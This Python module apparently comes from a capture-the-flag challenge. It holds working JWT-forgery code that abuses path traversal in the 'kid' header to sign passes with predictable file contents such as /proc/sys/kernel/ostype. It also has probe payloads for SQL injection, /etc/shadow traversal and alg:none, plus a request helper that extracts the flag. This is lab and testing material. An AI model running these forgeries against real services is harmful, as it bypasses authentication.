"""Shared JWT/HMAC and HTTP primitives for the keyring challenge.

Imported by `solve.py` (reference solver) and `exploit.py` (self-testing
verifier) so the pass forgery and transport live in exactly one place.

Pure standard library: signing is plain HMAC via hashlib, no PyJWT needed.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import re
import sys
import urllib.error
import urllib.request

HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

# KEYS_DIR is "/apps/keys" -- two levels below the filesystem root -- so "../../"
# escapes it. These files are regular, world-readable, and their contents are
# fixed and predictable, which is what makes them usable as signing keys.
KNOWN_CONTENT_FILES = (
    ("../../proc/sys/kernel/ostype", b"Linux\n"),
    ("../../proc/sys/kernel/randomize_va_space", b"2\n"),
)

DEFAULT_HOSTNAME = "keyring-prod-01"

# Colourise only on a terminal so piped output stays clean.
_COLOUR = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
GREEN = "\033[32m" if _COLOUR else ""
RED = "\033[31m" if _COLOUR else ""
DIM = "\033[2m" if _COLOUR else ""
BOLD = "\033[1m" if _COLOUR else ""
RESET = "\033[0m" if _COLOUR else ""

FLAG_RE = re.compile(r"[A-Za-z0-9_]+\{[^}]+\}")


def candidate_keys(hostname: str = DEFAULT_HOSTNAME):
    """Yield (kid, key_bytes) pairs: traversal target -> what the file contains."""
    yield from KNOWN_CONTENT_FILES
    yield ("../../etc/hostname", f"{hostname}\n".encode())


def parse_key(value: str) -> bytes:
    """Bytes for a CLI key argument, honouring escapes such as 'Linux\\n'."""
    return value.encode().decode("unicode_escape").encode("latin-1")


# --- JWT ---------------------------------------------------------------------


def b64url_encode(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def decode_segment(segment: str) -> dict:
    return json.loads(b64url_decode(segment))


def decode_token(token: str) -> tuple[dict, dict]:
    """Return (header, payload) without verifying anything."""
    header, payload, _ = token.split(".")
    return decode_segment(header), decode_segment(payload)


def describe(token: str) -> None:
    header, payload = decode_token(token)
    print(f"{DIM}header :{RESET} {json.dumps(header)}")
    print(f"{DIM}payload:{RESET} {json.dumps(payload)}")


def sign_raw(header: dict, claims: dict, key: bytes) -> str:
    """Sign with a fully caller-supplied header.

    Used by `forge`, and by the tester to send headers that are not well formed
    (`kid` absent, null, or a number) and see what the server says about them.
    """
    alg = header.get("alg", "HS256")
    signing_input = (
        b64url_encode(json.dumps(header, separators=(",", ":")).encode())
        + "."
        + b64url_encode(json.dumps(claims, separators=(",", ":")).encode())
    )
    if alg == "none" or alg not in HMAC_ALGS:
        return signing_input + "."
    signature = hmac.new(key, signing_input.encode(), HMAC_ALGS[alg]).digest()
    return signing_input + "." + b64url_encode(signature)


def forge(claims: dict, kid: str, key: bytes, alg: str = "HS256") -> str:
    """Sign an arbitrary pass with a key we control."""
    return sign_raw({"alg": alg, "typ": "JWT", "kid": kid}, claims, key)


# --- scenarios ---------------------------------------------------------------
#
# One list, shared by `tester.py` (which prints the debug panel's answer for
# each) and `tokens.py` (which prints the pass itself, for testing by hand), so
# the two can never drift apart.

OMIT = object()  # sentinel: build the header with no `kid` at all
DUMMY_KEY = b"not-the-key"  # a key we make up; whether the guards let it through is the point

READER_CLAIMS = {"sub": "reader", "role": "reader"}
EDITOR_CLAIMS = {"sub": "editor", "role": "editor"}


def kid_repr(kid) -> str:
    """How a `kid` value is shown in tables."""
    return "(absent)" if kid is OMIT else repr(kid)


def scenarios(hostname: str = DEFAULT_HOSTNAME):
    """One dict per scenario: label, kid, extra header fields, signing key."""
    probes = [
        {"label": "no kid header", "kid": OMIT, "key": DUMMY_KEY},
        {"label": "kid: null", "kid": None, "key": DUMMY_KEY},
        {"label": "kid: empty string", "kid": "", "key": DUMMY_KEY},
        {"label": "kid: whitespace only", "kid": "   ", "key": DUMMY_KEY},
        {"label": "kid: number", "kid": 7, "key": DUMMY_KEY},
        {"label": "kid: list", "kid": ["reader.key"], "key": DUMMY_KEY},
        {"label": "kid: reader.key", "kid": "reader.key", "key": DUMMY_KEY},
        {"label": "kid: editor.key", "kid": "editor.key", "key": DUMMY_KEY},
        {"label": "kid: sql injection", "kid": "' OR 1=1--", "key": DUMMY_KEY},
        {"label": "kid: sql injection (quoted)", "kid": '" OR "1"="1', "key": DUMMY_KEY},
        {"label": "kid: traversal, missing file", "kid": "../../etc/passwd", "key": DUMMY_KEY},
        {"label": "kid: traversal, unreadable file", "kid": "../../etc/shadow", "key": DUMMY_KEY},
        {"label": "kid: traversal, empty file", "kid": "../../etc/environment", "key": DUMMY_KEY},
        {"label": "kid: character device", "kid": "../../../dev/null", "key": DUMMY_KEY},
        {"label": "kid: pipe", "kid": "../../proc/self/fd/1", "key": DUMMY_KEY},
        {"label": "alg: none", "kid": "reader.key", "extras": {"alg": "none"}, "key": DUMMY_KEY},
        {"label": "alg: HS999", "kid": "reader.key", "extras": {"alg": "HS999"}, "key": DUMMY_KEY},
    ]

    # The payloads that are accepted, because the file they name has fixed,
    # public contents. Derived from candidate_keys so the two lists cannot drift.
    for kid, key in candidate_keys(hostname):
        probes.append(
            {
                "label": f"predictable file ({kid.rsplit('/', 1)[-1]})",
                "kid": kid,
                "key": key,
                "accepted": True,
            }
        )
    return probes


def token_for(scenario: dict, claims: dict) -> str:
    """Build the pass for one scenario."""
    header = {"alg": "HS256", "typ": "JWT", **scenario.get("extras", {})}
    if scenario["kid"] is not OMIT:
        header["kid"] = scenario["kid"]
    return sign_raw(header, claims, scenario["key"])


# --- HTTP --------------------------------------------------------------------


def http(url: str, method: str = "GET", body: dict | None = None, token: str | None = None):
    """Return (status, body_text); HTTP errors are returned, not raised."""
    data = json.dumps(body).encode() if body is not None else None
    request = urllib.request.Request(url, data=data, method=method)
    request.add_header("Accept", "application/json")
    if data is not None:
        request.add_header("Content-Type", "application/json")
    if token:
        request.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(request, timeout=10) as response:
            return response.status, response.read().decode(errors="replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode(errors="replace")
    except urllib.error.URLError as error:
        # Unreachable host, refused connection, timeout: report rather than raise.
        return 0, f"connection failed: {error.reason}"


def body_json(text: str) -> dict:
    """Parsed JSON body, or {} when the response was HTML."""
    try:
        data = json.loads(text)
    except json.JSONDecodeError:
        return {}
    return data if isinstance(data, dict) else {}


def body_field(text: str, field: str):
    """Best-effort read of a field from a JSON body or an HTML page."""
    value = body_json(text).get(field)
    if value is not None:
        return value
    match = re.search(rf"{field}[^A-Za-z0-9_]{{0,12}}([A-Za-z0-9_{{}}_\-\.]+)", text)
    return match.group(1) if match else None


def reader_pass(base: str, name: str = "reader"):
    """POST /login -> (status, token_or_None, raw_body). No account, no password."""
    status, text = http(f"{base}/login", "POST", {"name": name})
    return status, body_field(text, "token"), text


def fetch_html(base: str, path: str):
    """GET a page the way a browser would, so the HTML branch is exercised."""
    request = urllib.request.Request(f"{base}{path}")
    request.add_header("Accept", "text/html,application/xhtml+xml")
    try:
        with urllib.request.urlopen(request, timeout=10) as response:
            return response.status, response.read().decode(errors="replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode(errors="replace")
    except urllib.error.URLError as error:
        return 0, f"connection failed: {error.reason}"


def extract_flag(text: str) -> str:
    """Pull the flag out of a JSON body or a rendered HTML page."""
    value = body_json(text).get("flag") or text
    match = FLAG_RE.search(value)
    return match.group(0) if match else value.strip()
